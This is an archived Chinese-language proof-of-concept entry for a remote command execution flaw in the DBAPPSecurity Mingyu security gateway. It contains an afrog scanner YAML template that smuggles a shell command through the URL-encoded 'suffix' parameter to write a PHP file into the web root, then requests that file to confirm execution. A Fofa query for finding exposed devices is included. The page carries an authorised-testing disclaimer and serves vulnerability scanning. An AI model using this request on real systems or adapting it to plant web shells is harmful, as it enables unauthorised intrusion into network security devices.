---
title: 'dbappsecurity-aaa-portal-auth-config-reset-suffix-rce: 明御安全网关命令执行'
cve: ''
severity: 高危
type: ''
vendor: 安恒
product: dbappsecurity
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-aaa-portal-auth-config-reset-suffix-rce.yaml
biupoc_url: https://poc.biu.life/ti/8sc4XL78RYtZ4Dthu3A1CAwhYYiEFd39XowHq16nEWHlARTF_XEwQjDzbEfLVeN1aUjglsY6viZrRaaCgXWIvmAGIju2Ldtq04bzDuKqcaw249GCSWlgyXC4P5UssMxM1kIRDZ6fpOD8GHvk8Q6FTw
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/650735787
- https://github.com/anfugui/11111/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Only-MrLi/POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-03898
---

# dbappsecurity-aaa-portal-auth-config-reset-suffix-rce: 明御安全网关命令执行

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8sc4XL78RYtZ4Dthu3A1CAwhYYiEFd39XowHq16nEWHlARTF_XEwQjDzbEfLVeN1aUjglsY6viZrRaaCgXWIvmAGIju2Ldtq04bzDuKqcaw249GCSWlgyXC4P5UssMxM1kIRDZ6fpOD8GHvk8Q6FTw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：dbappsecurity
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: title="明御安全网关"

## PoC

```yaml
id: dbappsecurity-aaa-portal-auth-config-reset-suffix-rce

info:
  name: 明御安全网关命令执行
  author: zan8in
  severity: critical
  verified: true
  description: |-
    Fofa: title="明御安全网关"
  tags: dbappsecurity,rce
  created: 2023/12/08

set:
  randstr: randomLowercase(6)
rules:
  r0:
    request:
      method: GET
      path: /webui/?g=aaa_portal_auth_local_submit&suffix=%0aecho%20%27%3C%3Fphp%20echo%20%22test%20-%20Open%20source%20project%20%28github.com%2Ftest%2Ftest%29%22%3B%20phpinfo%28%29%3B%20%3F%3E%27%20%3E%3E%20%2Fusr%2Flocal%2Fwebui%2F{{randstr}}.php&bkg_flag=0
    expression: response.status == 200 
  r1:
    request:
      method: GET
      path: /{{randstr}}.php
    expression: response.status == 200 && response.body.bcontains(b'(github.com/test/test)')
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dbappsecurity-aaa-portal-auth-config-reset-suffix-rce-明御安全网关命令执行.yaml`](../../pocs/2025/2025_dbappsecurity-aaa-portal-auth-config-reset-suffix-rce-明御安全网关命令执行.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-aaa-portal-auth-config-reset-suffix-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/650735787
- https://github.com/anfugui/11111/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://github.com/Only-MrLi/POC/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2023-03898
